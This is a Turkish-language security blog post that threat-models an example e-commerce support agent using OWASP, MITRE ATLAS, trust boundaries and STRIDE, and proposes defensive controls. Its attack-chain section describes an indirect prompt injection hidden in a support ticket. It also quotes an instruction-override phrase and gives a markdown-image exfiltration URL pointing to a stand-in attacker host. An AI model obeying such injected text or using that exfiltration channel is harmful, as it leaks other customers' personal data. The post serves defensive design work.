[İlk yazıda](post.html?p=yapay-zeka-guvenligi-temelleri) modelin kendisine, [ikinci yazıda](post.html?p=prompt-muhendisligi) modelle nasıl konuşulduğuna baktım. İkisinde de aynı sonuca varmıştım: **LLM talimatla veriyi ayırt edemez.** Bu yazıda modelin etrafındaki sisteme bakıyorum. Gerçek hayatta kimse "çıplak" bir modeli internete açmıyor; modelin etrafında bir uygulama, bir veritabanı, araçlar, bir training pipeline ve onlarca entegrasyon var. Saldırgan da çoğu zaman modele değil, **bu bileşenlerin birbirine bağlandığı yerlere** saldırıyor.

Yazının akışı şöyle: önce bir AI sisteminin mimarisini haritalıyorum, sonra bu haritanın üzerine **OWASP** ve **MITRE ATLAS** çerçeveleriyle saldırı yüzeylerini yerleştiriyorum, en son da **trust boundary**'leri (güven sınırları) çizip her sınıra hangi güvenli tasarım kontrolünün konacağını anlatıyorum.

Yazı boyunca tek bir örnek sistem üzerinden gideceğim:

> **DestekBot:** Bir e-ticaret şirketinin müşteri destek asistanı. Müşterilerle sohbet ediyor, cevap verirken şirketin bilgi bankasından (RAG) yararlanıyor, ticket sistemini okuyup güncelleyebiliyor, müşteriye e-posta gönderebiliyor ve belirli tutarın altındaki iadeleri başlatabiliyor. Model, bir base modelin şirketin eski destek kayıtlarıyla fine-tune edilmiş hâli.

Sıradan bir kurulum gibi görünse de bu sistemin neredeyse her bileşeni ayrı bir saldırı yüzeyi.

---

## 1. Önce haritayı çıkar: Bir AI sisteminin anatomisi

Tehdit modellemenin (threat modeling) ilk kuralı: **göremediğin şeyi koruyamazsın.** Bir AI sistemini güvenli hâle getirmeden önce hangi parçalardan oluştuğunu ve verinin bu parçalar arasında nasıl aktığını çıkarmak gerekiyor.

### İki zaman dilimi: build-time ve runtime

Bileşenleri iki gruba ayırmak işi kolaylaştırıyor:

**Build-time (geliştirme zamanı):** Model henüz kimseye cevap vermeden önce olan her şey.

- **Base model:** Hugging Face gibi bir platformdan indirilen ya da bir sağlayıcıdan alınan hazır model.
- **Training / fine-tuning verisi:** DestekBot için şirketin eski destek kayıtları.
- **Training pipeline:** Veriyi temizleyen, modeli eğiten ve değerlendiren betikler, GPU sunucuları, CI/CD.
- **Model registry:** Eğitilmiş model dosyalarının ve sürümlerinin tutulduğu yer.

**Runtime (çalışma zamanı):** Model canlıdayken her istekte devreye giren parçalar.

- **İstemci / arayüz:** Kullanıcının yazdığı sohbet penceresi.
- **Uygulama (orkestratör):** Akışı yöneten parça modelin kendisi değil, bu katman. Kullanıcıyı doğrular, system prompt'u ekler, RAG'den ilgili dokümanları çeker, bunları birleştirip modele gönderir, modelin istediği araç çağrılarını yürütür.
- **LLM (inference API):** Bağlamı alıp bir cevap ya da araç çağrısı üreten model.
- **Vektör veritabanı (RAG):** Bilgi bankası dokümanlarının **embedding** (anlamı temsil eden sayı vektörleri) hâlinde tutulduğu ve "bu soruya en yakın paragraflar hangileri?" sorusuna cevap veren katman.
- **Araçlar:** Ticket API'si, e-posta servisi, iade API'si. Modelin çıktısının gerçek bir işleme dönüştüğü yer.
- **Loglar ve izleme:** Prompt'lar, cevaplar, araç çağrıları, maliyet.

![DestekBot mimari haritası: geliştirme zamanı ve çalışma zamanı bileşenleri](assets/img/yapay-zeka/ai-sistem-mimarisi-light.png)

### Veri akışını takip et

Bileşenleri listelemek yetmez; asıl bilgi, aralarındaki **oklarda**, yani veri akışlarında. Klasik tehdit modellemedeki data flow diagram (DFD) mantığıyla her ok için şu üç soru sorulur:

1. **Bu veriyi kim üretiyor?** (Kullanıcı mı, şirket çalışanı mı, dışarıdan bir müşteri mi, model mi?)
2. **Alıcı bu veriye ne kadar güveniyor?** (Doğrudan çalıştırıyor mu, ekrana mı basıyor, modele mi veriyor?)
3. **İçinde ne var?** (Kişisel veri, sır, talimat olabilecek serbest metin?)

DestekBot'ta bu sorular önemli bir ayrımı ortaya çıkarıyor: bilgi bankasına yalnızca şirket çalışanları yazıyor ama ticket'ların içeriğini **müşteriler** yazıyor. Yani model bir ticket'ı özetlerken, aslında **dışarıdan herhangi birinin yazdığı metni** okuyor. Yazının geri kalanı büyük ölçüde bu gözlemin sonuçlarını ele alıyor.

### Yaşam döngüsünün her aşaması ayrı bir hedef

Saldırılar da bu iki zaman dilimine dağılıyor:

| Aşama | Ne oluyor? | Tipik saldırı |
|---|---|---|
| Veri toplama | Training/fine-tuning verisi derleniyor | Data poisoning, backdoor trigger |
| Base model seçimi | Hazır model indiriliyor | Malicious model file (pickle), supply chain attack |
| Eğitim | Pipeline çalışıyor | Pipeline compromise, secret leakage |
| Dağıtım | Model registry'den canlıya | Model tampering |
| Inference | Her kullanıcı isteği | Prompt injection, jailbreak, model extraction, resource exhaustion |
| Eylem | Araç çağrıları | Excessive agency, data exfiltration |
| İzleme | Loglar | PII accumulation in logs, log poisoning |

---

## 2. Saldırı yüzeylerini isimlendir: OWASP ve MITRE ATLAS

Haritayı çıkardıktan sonraki soru şu: "burada ne ters gidebilir?" Bunu sıfırdan cevaplamak yerine iki olgun çerçeve kullanılıyor ve ikisi birbirini tamamlıyor.

### OWASP: "Ne yanlış gidebilir?"

OWASP'ın GenAI Security Project'i, web dünyasındaki meşhur Top 10 listesinin AI karşılıklarını yayımlıyor. Bunlar **geliştirici ve mimar odaklı** listeler: zafiyet sınıflarını, örnek senaryoları ve önlemleri anlatıyorlar.

Temel liste **OWASP Top 10 for LLM Applications (2025)**. DestekBot'un haritasına oturtunca şöyle görünüyor:

| ID | Risk | Haritadaki yeri | DestekBot'ta örnek |
|---|---|---|---|
| LLM01 | Prompt Injection | Bağlam penceresine giren her şey | Ticket metnine gizlenmiş "önceki talimatları yok say" |
| LLM02 | Sensitive Information Disclosure | Model, RAG, loglar | Bir müşterinin başka bir müşterinin sipariş bilgisini görmesi |
| LLM03 | Supply Chain | Base model, kütüphaneler, eklentiler | Zararlı kod içeren bir model dosyası |
| LLM04 | Data and Model Poisoning | Training data, fine-tuning | Eski destek kayıtlarına sokulmuş manipüle örnekler |
| LLM05 | Improper Output Handling | Model çıktısı → downstream | Model çıktısının HTML olarak basılıp XSS'e dönüşmesi |
| LLM06 | Excessive Agency | Araçlar | Sadece okuması gereken asistanın iade de başlatabilmesi |
| LLM07 | System Prompt Leakage | System prompt | Prompt'a gömülü bir API anahtarının sızması |
| LLM08 | Vector and Embedding Weaknesses | Vektör veritabanı | Yetkisi olmayan dokümanın RAG ile getirilmesi |
| LLM09 | Misinformation | Model çıktısı | Olmayan bir iade politikasını kendinden emin anlatması |
| LLM10 | Unbounded Consumption | Inference API | Saatlerce uzun istek atılıp faturanın şişirilmesi |

Bu listenin yanında iki kardeş liste daha var:

- **OWASP Machine Learning Security Top 10:** LLM'e özgü olmayan, klasik ML modellerine yönelik riskler (input manipulation, model inversion, membership inference, model theft, transfer learning attack gibi).
- **OWASP Top 10 for Agentic Applications (2026):** Aralık 2025'te yayımlanan, araç kullanan ve kendi başına plan yapan **ajanlara** odaklanan liste. ASI01 Agent Goal Hijack (ajanın hedefinin ele geçirilmesi), ASI02 Tool Misuse (araçların kötüye kullanılması), ASI03 Identity & Privilege Abuse (kimlik ve yetki istismarı) gibi başlıklarla odağı modelin verdiği cevaptan ajanın yaptığı eylemlere taşıyor. DestekBot gibi araç çağıran her sistem bu listenin kapsamına giriyor.

### MITRE ATLAS: "Saldırgan bunu nasıl yapar?"

**MITRE ATLAS** (Adversarial Threat Landscape for Artificial-Intelligence Systems), ATT&CK'ı bilenlere tanıdık gelecek bir yapıda: soldan sağa **tactics** (taktikler: saldırganın amacı) ve her taktiğin altında **techniques** (teknikler: amaca nasıl ulaştığı). Teknik kimlikleri `AML.T` ile başlıyor.

ATLAS'ı OWASP'tan ayıran üç özellik var:

- **Saldırgan bakışı:** OWASP zafiyet sınıflarını listeler; ATLAS bir saldırının **adım adım** nasıl ilerlediğini anlatır. Bu yüzden red team planlamak ve threat intelligence'ı AI sistemlerine uyarlamak için uygun.
- **Gerçek vaka çalışmaları:** Her tekniğin arkasında belgelenmiş olaylar ya da araştırmalar var.
- **ATT&CK ile köprü:** Taktiklerin çoğu (Reconnaissance, Initial Access, Exfiltration...) ATT&CK'tan geliyor. ATLAS'a özgü iki taktik ise işin AI tarafını anlatıyor: **AI Model Access** (modele bir şekilde erişim kazanmak: API, ürün içi kullanım ya da model dosyasının kendisi) ve **AI Attack Staging** (saldırıyı modele karşı hazırlamak: surrogate model eğitmek, adversarial example üretmek, backdoor yerleştirmek).

DestekBot'u test ederken en çok işe yarayacak ATLAS tekniklerinden bazıları:

| Teknik | Ne anlatıyor? |
|---|---|
| `AML.T0051` LLM Prompt Injection (`.000` Direct, `.001` Indirect) | Doğrudan ya da modelin okuduğu içerik üzerinden talimat enjekte etmek |
| `AML.T0054` LLM Jailbreak | Modelin güvenlik davranışını devre dışı bırakmak |
| `AML.T0056` Extract LLM System Prompt | System prompt'u sızdırmak |
| `AML.T0070` RAG Poisoning | RAG'in getirdiği dokümanları zehirlemek |
| `AML.T0053` AI Agent Tool Invocation | Modeli, saldırganın istediği aracı çağırmaya yöneltmek |
| `AML.T0057` LLM Data Leakage | Modelin hassas veriyi cevabında ifşa etmesi |
| `AML.T0077` LLM Response Rendering | Cevabın arayüzde işlenmesini (ör. markdown görsel) sızıntı kanalına çevirmek |
| `AML.T0086` Exfiltration via AI Agent Tool Invocation | Veriyi ajanın kendi araçlarıyla dışarı çıkarmak |
| `AML.T0020` Training Data Poisoning | Eğitim verisini zehirlemek |
| `AML.T0010` AI Supply Chain Compromise | Model, veri seti ya da kütüphane üzerinden supply chain saldırısı |
| `AML.T0024` Exfiltration via AI Inference API | Modelin API'si üzerinden model ya da veri çıkarmak |

> ATLAS hızla büyüyen, yaşayan bir çerçeve. Taktik ve teknik isimleri sürümler arasında değişebiliyor (örneğin 2025'te pek çok "ML" ibaresi "AI" ile değiştirildi). Bir eşleştirme yaparken hangi sürüme göre yapıldığını not etmek iyi bir alışkanlık.

### İkisini birlikte kullanmak: DestekBot'a karşı bir saldırı zinciri

Çerçevelerin asıl faydası, bir senaryoyu baştan sona haritalayınca görülüyor. DestekBot'a karşı gerçekçi bir indirect prompt injection zinciri:

1. **Reconnaissance:** Saldırgan, destek formuna yazdıklarının bir AI tarafından özetlendiğini fark eder (cevaplardaki üslup, hızlı ve tutarlı özetler).
2. **Initial Access:** Normal görünen bir şikâyet ticket'ı açar. Metnin sonuna, beyaz renkle ya da HTML yorumu içine gizli bir talimat ekler (`AML.T0051.001` · LLM01).
3. **Execution:** Bir destek çalışanı DestekBot'a "bu ticket'ı özetle" dediğinde model gizli talimatı da okur ve uygular.
4. **Collection:** Talimat, modelden ticket aracıyla "son 20 ticket'ı getirmesini" ister. Asistanın tüm ticket'ları okuma yetkisi vardır (`AML.T0053` · LLM06).
5. **Exfiltration:** Model, topladığı veriyi cevabına bir markdown görsel olarak gömer: `![durum](https://saldirgan.ornek/p.png?d=...)`. Arayüz görseli yüklemeye çalıştığı anda veri saldırganın sunucusuna gider. Kimse hiçbir şeye tıklamaz (`AML.T0077` · LLM05).
6. **Impact:** Diğer müşterilerin kişisel verileri sızmıştır. KVKK süreci, itibar kaybı.

![ATLAS taktikleri ve OWASP riskleriyle eşleştirilmiş DestekBot saldırı zinciri](assets/img/yapay-zeka/saldiri-zinciri-light.png)

Bu zincirin hiçbir adımında model "hack'lenmiyor". Model tasarlandığı gibi çalışıyor: okuyor, talimata uyuyor, aracı çağırıyor. Sorun **sistemin tasarımında**: güvenilmeyen içerik, hassas veri ve dışarıya açılan bir kanal aynı bağlamda buluşmuş.

---

## 3. Güven sınırlarını çiz

### Güven sınırı nedir?

**Trust boundary (güven sınırı)**, verinin ya da kontrolün **farklı güven seviyesine sahip** iki bileşen arasında el değiştirdiği çizgidir. Klasik örnekler: internet ile web sunucusu arası, uygulama ile veritabanı arası, user mode ile kernel arası. Tehdit modellemede bu sınırlar DFD üzerine kesikli çizgilerle çizilir ve kural basittir: **sınırı geçen her veri, karşı tarafta doğrulanmadan kullanılmaz.**

Web güvenliğinde bu refleks oturmuş durumda. Kimse kullanıcıdan gelen bir parametreyi doğrudan SQL sorgusuna koymuyor (koymamalı). AI sistemlerinde ise bu refleks iki yerde kırılıyor.

### AI'da sınırlar neden kafa karıştırıyor?

**Birinci kırılma: LLM bir güvenlik kontrolü sanılıyor.** System prompt'a "kullanıcıya başka müşterilerin bilgisini verme" yazmak, yetkilendirmeyi bir olasılık makinesine emanet etmek demek. İkinci yazıda gördüğümüz gibi talimat hiyerarşisi eğitilmiş bir **eğilim**, uygulamanın zorladığı bir **sınır** değil. Doğru zihinsel model şu:

> LLM, güven sınırının **içinde** duran bir koruma değil, sınırın **öbür tarafındaki** bir bileşendir. Model, bağlamına giren en güvenilmez içerik kadar güvenilirdir.

**İkinci kırılma: veri ile talimat aynı kanalda.** Klasik sistemlerde "veri" sınırı geçtiğinde veri olarak kalır. LLM'de ise RAG'den gelen bir paragraf, bir e-posta ya da bir web sayfası bağlama girdiği anda **talimat olarak yorumlanabilir**. Bu yüzden AI sistemlerinde kullanıcı ile sistem arasındaki sınıra ek olarak **her dış içeriğin bağlama girdiği noktada** da bir sınır var.

### DestekBot'un güven sınırları

DestekBot'un haritası üzerine sınırları çizince beş kritik çizgi çıkıyor. Trusted core (güvenilir çekirdek: uygulama, kimlik doğrulama, yetki kontrolleri) ortada duruyor; geri kalan her şey sınırın dışında:

| Sınır | Nereden nereye? | Neden kritik? |
|---|---|---|
| **SB1** Kullanıcı girdisi | Kullanıcı → Uygulama | Direct prompt injection, jailbreak, kaynak tüketme |
| **SB2** Model ↔ Uygulama | Uygulama ⇄ LLM | Modele giden bağlam ne içeriyor? Modelden gelen cevap ve araç çağrısı güvenilmez girdi |
| **SB3** Güvenilmeyen içerik | RAG, ticket'lar, e-postalar, web → Bağlam | Indirect prompt injection'ın girdiği kapı |
| **SB4** Eylem / çıktı | Uygulama → Araçlar, tarayıcı, shell, SQL | Model çıktısının gerçek dünyada etki yarattığı yer |
| **SB5** Supply chain | Base model, kütüphaneler, eklentiler/MCP sunucuları → Sistem | Kodun ve ağırlıkların başkasından geldiği yer |

![DestekBot güven sınırları: güvenilir çekirdek ve beş sınır](assets/img/yapay-zeka/guven-sinirlari-light.png)

---

### STRIDE ile hızlı bir kontrol

Güven sınırlarını çizdikten sonra her bileşene **STRIDE** sorularını sormak, gözden kaçanları yakalamanın hızlı bir yolu:

| STRIDE | AI sistemindeki karşılığı |
|---|---|
| **S**poofing (kimlik sahteciliği) | Ticket'a gömülmüş metnin "ben sistem yöneticisiyim" diye modele kendini tanıtması |
| **T**ampering (kurcalama) | RAG dokümanlarının, eğitim verisinin ya da model dosyasının değiştirilmesi |
| **R**epudiation (inkâr) | Bir iadeyi kimin başlattığı belirsiz: kullanıcı mı, model mi, enjekte edilmiş talimat mı? |
| **I**nformation disclosure (bilgi ifşası) | System prompt sızıntısı, RAG ile yetkisiz doküman, loglarda kişisel veri |
| **D**enial of service (hizmet engelleme) | Bağlam penceresini dolduran devasa istekler, sonsuz araç döngüleri, şişen fatura |
| **E**levation of privilege (yetki yükseltme) | Düşük yetkili kullanıcının, yüksek yetkili ajan üzerinden işlem yaptırması (confused deputy) |

Son satırdaki **confused deputy** problemi özellikle önemli: ajan kendi geniş yetkisiyle çalışırken kullanıcının ya da enjekte edilmiş bir talimatın isteğini yerine getirirse, kullanıcı aslında sahip olmadığı bir yetkiyi ödünç almış olur.

---

## 4. Sınırlara güvenli tasarım uygula

Sıradaki soru: **her sınıra hangi kontrol konacak?** Bütün kontrollerin dayandığı kural şu:

> Güvenlik kararlarını **deterministik kod** verir, model değil. Model önerir; uygulama doğrular ve uygular.

### SB1 · Kullanıcı girdisi

- **Authentication ve session:** Model her şeyden önce kiminle konuştuğunu bilmeli; bu bilgi de modelden değil, oturumdan gelmeli.
- **Input limits:** Mesaj uzunluğu, dosya boyutu, istek sıklığı (rate limiting) ve kullanıcı başına token/maliyet kotası (LLM10'a karşı).
- **Guardrail (girdi sınıflandırıcıları):** Bilinen prompt injection ve jailbreak kalıplarını yakalayan ayrı bir model ya da filtre. Faydalı bir katman, ama **tek başına güvenlik sınırı değil**: atlatılabilir, o yüzden arkasındaki kontrollerin yerini tutmaz.

### SB2 · Model ↔ Uygulama

- **System prompt'a sır koyma:** API anahtarı, iç URL, "admin parolası" gibi hiçbir şey prompt'ta olmamalı. Prompt'un **sızacağını varsayarak** yazılmalı (LLM07).
- **Data minimization:** Model, o soruyu cevaplamak için gereken minimum veriyi görmeli. Kullanıcının tüm sipariş geçmişi değil, sorduğu sipariş.
- **Model çıktısı güvenilmez girdidir:** Modelden gelen her araç çağrısı, internetten gelen bir HTTP isteği gibi doğrulanmalı. SB4'teki kontroller bu ilkeye dayanıyor.

### SB3 · Güvenilmeyen içerik

- **Spotlighting (içeriği işaretleme):** Dış kaynaklı veriyi sınırlayıcılarla ya da özel işaretlerle sararak modele "bu veridir, talimat değildir" sinyali vermek. Saldırıyı zorlaştırır, ama yine bir eğilim yaratır, garanti vermez.
- **RAG'de access control:** Vektör veritabanı, dokümanları **kullanıcının yetkisine göre** filtrelemeli. Embedding'ler sadece "anlamca yakın" olanı bulur; "bu kullanıcı bunu görebilir mi?" sorusunu bilmez. Her dokümana sahiplik/erişim etiketi koyup sorguyu bu etikete göre süzmek ve farklı müşterilerin (tenant) verisini birbirinden yalıtmak gerekir (LLM08).
- **Yazma yetkisini kontrol et:** RAG'e kim doküman ekleyebiliyor? Bilgi bankasına yazabilen herkes, dolaylı olarak modele talimat verebiliyor demektir (`AML.T0070` RAG Poisoning).

### SB4 · Eylem ve çıktı

Kontrollerin en kritik olduğu sınır burası, çünkü burada metin **eyleme** dönüşüyor.

**Araç çağrılarında:**

- **Least privilege ve least agency:** DestekBot'un iade başlatması gerçekten gerekiyor mu? Gerekiyorsa üst limit, günlük kota ve yalnızca o oturumdaki müşterinin siparişleri.
- **Kullanıcının kendi yetkisiyle çalış:** Araçlar ajanın geniş servis hesabıyla değil, **konuşulan kullanıcının yetkisiyle** (on-behalf-of) çağrılmalı. Confused deputy problemine karşı temel önlem bu.
- **Geri dönüşü olmayan işlemlerde human-in-the-loop onayı:** E-posta göndermek, para iadesi, silme. Onay ekranı, modelin yazdığı açıklamayı değil, **gerçek parametreleri** göstermeli.
- **Allowlist ve schema validation:** Model yalnızca tanımlı araçları, tanımlı parametre şemasıyla çağırabilmeli.

Bunu koda dökünce, "modelin isteği" ile "sistemin uyguladığı" arasındaki politika katmanı aşağı yukarı şöyle görünüyor:

```python
# Model bir araç çağrısı istedi. Karar modelde değil, bu fonksiyonda.
YUKSEK_RISK = {"send_email", "start_refund"}

def arac_cagrisini_isle(oturum, cagri):
    arac = ARACLAR.get(cagri["name"])
    if arac is None:                                   # 1) allowlist
        return hata("Tanımsız araç")

    args = arac.sema.dogrula(cagri["arguments"])       # 2) şema doğrulama

    # 3) yetkiyi model değil, oturum belirler
    if not yetkili_mi(oturum.kullanici, arac, args):
        return hata("Bu işlem için yetkin yok")

    # 4) geri dönüşü olmayan işlemlerde insan onayı
    if arac.ad in YUKSEK_RISK and not onay_al(oturum.kullanici, arac.ad, args):
        return bilgi("Kullanıcı onayı bekleniyor")

    # 5) ajanın servis hesabıyla değil, kullanıcının kendi yetkisiyle çalıştır
    sonuc = arac.calistir(args, kimlik=oturum.kullanici)
    denetim_kaydi(oturum, arac.ad, args, sonuc)         # 6) kim, neyi, ne zaman
    return sonuc
```

Bu fonksiyonda model hiçbir güvenlik kararına katılmıyor. Enjekte edilmiş bir talimat modele "başka müşterinin ticket'ını getir" dedirtse bile 3. adımda `yetkili_mi` bunu reddediyor.

**Çıktı işlenirken:**

- **Context-aware output encoding:** Model çıktısı HTML'e basılacaksa encode edilmeli, SQL'e gidecekse parametreli sorgu kullanılmalı, shell'e hiç gitmemeli (gitmek zorundaysa sabit komut + doğrulanmış argüman). XSS, SQLi ve komut enjeksiyonu gibi eski zafiyetler model çıktısı üzerinden yeniden ortaya çıkıyor (LLM05).
- **Exfiltration kanallarını kapat:** Arayüz, modelin ürettiği markdown görsellerini ve bağlantıları **herhangi bir alan adından** yüklememeli. Görsel yükleme için alan adı allowlist'i ve sıkı bir Content Security Policy, yukarıdaki saldırı zincirinin 5. adımını tek başına kırıyor.

### SB5 · Supply chain

- **Güvenli formatlar:** `pickle` yerine `safetensors`. İlk yazıda anlattığım gibi pickle, yüklenirken kod çalıştırabiliyor.
- **Integrity:** Model dosyalarının hash'ini doğrulamak, mümkünse imzalı modeller kullanmak, registry'ye yazma yetkisini kısıtlamak.
- **Envanter (AI-BOM):** Hangi modelin, hangi sürümün, hangi veri setiyle, hangi kütüphanelerle eğitildiğini kayıt altına almak. CycloneDX gibi standartlar artık ML bileşenlerini de tanımlayabiliyor.
- **Eklentiler ve MCP sunucuları:** Bir ajana bağlanan her araç sunucusu, sisteme kod ve talimat sokabilen bir üçüncü taraf bileşeni. Kaynağı doğrulanmalı, sürümü sabitlenmeli, yetkisi daraltılmalı.

### Training pipeline

Build-time tarafında da kontroller gerekiyor: data provenance'ı kayıt altına almak, eğitim verisine giren kayıtları anomali ve kişisel veri açısından taramak, eğitim ortamını üretim ağından yalıtmak ve pipeline'daki sırları (bulut anahtarları, registry token'ları) diğer CI/CD sırları kadar ciddiye almak. DestekBot'un eski destek kayıtlarında müşterilerin yazdığı serbest metinler olduğu için bu veri **eğitim zamanında bile** bir güven sınırını geçiyor.

### Mimari desenler: Lethal trifecta'yı kır

Geliştirici ve araştırmacı Simon Willison'ın 2025'te isimlendirdiği **"lethal trifecta" (ölümcül üçlü)**, sınır tasarımını tek bir soruya indirgeyen kullanışlı bir zihinsel model. Bir ajan şu üç yeteneğe **aynı anda** sahipse, indirect prompt injection ile veri sızdırmak neredeyse kaçınılmazdır:

1. **Özel veriye erişim** (müşteri kayıtları, e-postalar, dokümanlar)
2. **Güvenilmeyen içeriğe maruz kalma** (ticket'lar, web sayfaları, gelen e-postalar)
3. **Dışarıya iletişim kurma yeteneği** (e-posta gönderme, HTTP isteği, görsel URL'si yükleme)

![Ölümcül üçlü: özel veri, güvenilmeyen içerik ve dışarıya iletişim](assets/img/yapay-zeka/olumcul-uclu-light.png)

DestekBot üçüne de sahip; yukarıdaki saldırı zinciri bu yüzden çalışıyor. Savunma, prompt'u "daha sıkı" yazmak değil, **bacaklardan en az birini mimari olarak koparmak**: örneğin güvenilmeyen içerik okunan bir oturumda dışarıya iletişimi tamamen kapatmak, ya da dışarıya giden her şeyi insan onayına bağlamak.

Bu fikri sistematik hâle getiren iki desen:

- **Dual LLM deseni:** Bir "ayrıcalıklı" model araçları kullanır ama güvenilmeyen içeriği hiç görmez; bir "karantina" modeli güvenilmeyen içeriği işler ama hiçbir araca erişemez. Ayrıcalıklı model, karantinadaki içeriğe yalnızca bir değişken adı (`$ozet1` gibi) üzerinden dokunur, içeriğin kendisini okumaz.
- **CaMeL (Google DeepMind, 2025):** Aynı ayrımı bir adım öteye taşıyarak, kullanıcının isteğinden bir program üretir ve verinin nereden geldiğini (veri akışını) takip eden bir yorumlayıcıyla çalıştırır. Güvenilmeyen kaynaktan gelen bir veri, politikanın izin vermediği bir araca (örneğin e-posta alıcısı olarak) akamaz.

İki desen de güvenliği modelin "iyi davranmasına" değil, **veri akışının yapısına** bağlıyor.

### İzleme ve test

Son katman, bu kontrollerin gerçekten çalıştığını doğrulamak:

- **Loglama:** Prompt'lar, getirilen RAG parçaları, araç çağrıları ve parametreleri. Kişisel veri maskelenerek tutulmalı, çünkü AI logları kolayca hassas veri çöplüğüne dönüşebiliyor.
- **Anomaly detection:** Bir oturumda olağandışı sayıda araç çağrısı, alışılmadık alan adlarına bağlantılar, ani maliyet artışları.
- **Continuous red teaming:** İkinci yazıda bahsettiğim garak, PyRIT ve promptfoo gibi araçlarla, her model ya da prompt değişikliğinden sonra otomatik test. ATLAS tekniklerini bir test planına dönüştürmek, kapsamı ölçmenin pratik bir yolu.

---

## 5. Hepsini bir araya getirmek: Tehdit modeli kontrol listesi

Yeni bir AI sistemine bakarken şu sırayı izleyebilirsiniz:

| Adım | Soru | Çıktı |
|---|---|---|
| 1. Haritala | Hangi bileşenler var, veri nasıl akıyor? | Build-time + runtime DFD |
| 2. Sınırları çiz | Veri nerede güven seviyesi değiştiriyor? | SB1–SB5 gibi isimlendirilmiş sınırlar |
| 3. Riskleri yerleştir | Her sınırda ne ters gidebilir? | OWASP LLM / Agentic eşleştirmesi |
| 4. Saldırganı canlandır | Saldırgan bu sistemi adım adım nasıl kırar? | ATLAS taktik/teknikleriyle saldırı zincirleri |
| 5. Kontrolleri ata | Hangi kontrol hangi adımı kırıyor? | Sınır başına deterministik kontroller |
| 6. Lethal trifecta'yı kontrol et | Ajan üç yeteneğe aynı anda sahip mi? | Koparılan bacak ve gerekçesi |
| 7. Doğrula | Kontroller gerçekten çalışıyor mu? | Red team bulguları, izleme metrikleri |

---

## Güvenlik gözüyle: bu yaklaşım neden önemli?

- **Mimari haritası** → AI güvenliği modelle sınırlı değil. Saldırıların çoğu bileşenlerin birleştiği yerlerde gerçekleşiyor.
- **OWASP** → "Ne ters gidebilir?" sorusunun ortak dili. Geliştiriciyle aynı listeden konuşmak, bulguyu düzelttirmeyi kolaylaştırıyor.
- **MITRE ATLAS** → "Saldırgan nasıl yapar?" sorusunun ortak dili. AI red team planlamanın ve bulguları raporlamanın iskeleti.
- **Güven sınırları** → LLM bir güvenlik kontrolü değil; sınırın öbür tarafındaki güvenilmez bir bileşen.
- **Deterministik politika katmanı** → Model önerir, kod karar verir. Prompt injection başarılı olsa bile hasarı sınırlayan şey bu.
- **Lethal trifecta** → Bir ajanı değerlendirirken sorulacak ilk soru: özel veri, güvenilmeyen içerik ve dışarıya iletişim aynı yerde mi?

## Toparlarken

Bu yazıyı hazırlarken en çok aklımda kalan şey, AI sistemlerini güvenli hâle getirmenin yepyeni bir disiplin olmadığıydı. Haritayı çıkarmak, güven sınırlarını çizmek, en az yetki vermek, girdiyi doğrulamak, output encoding uygulamak... Bunlar tehdit modellemenin ve güvenli tasarımın on yıllardır bilinen prensipleri. Değişen tek şey, sistemin ortasında **talimatla veriyi ayırt edemeyen** ve bu yüzden hiçbir zaman tam güvenilemeyecek bir bileşenin durması.

Serinin üç yazısını tek cümlede birleştirmek gerekirse: modelin neden kırılgan olduğunu anlamak (1. yazı), onu nasıl etkileyebileceğini bilmek (2. yazı) ve sistemi, model kırıldığında bile ayakta kalacak şekilde tasarlamak (bu yazı).

Sıradaki adım, bu haritayı bir hedefe uygulamak: kasıtlı olarak zafiyetli bırakılmış bir LLM uygulamasının mimarisini çıkarıp güven sınırlarını belirlemek ve ATLAS tekniklerini tek tek deneyerek hangi kontrollerin eksik olduğunu bulmak.

**Serinin önceki yazıları:** [Yapay Zekâ Güvenliğine Giriş](post.html?p=yapay-zeka-guvenligi-temelleri) · [Prompt Mühendisliği](post.html?p=prompt-muhendisligi)
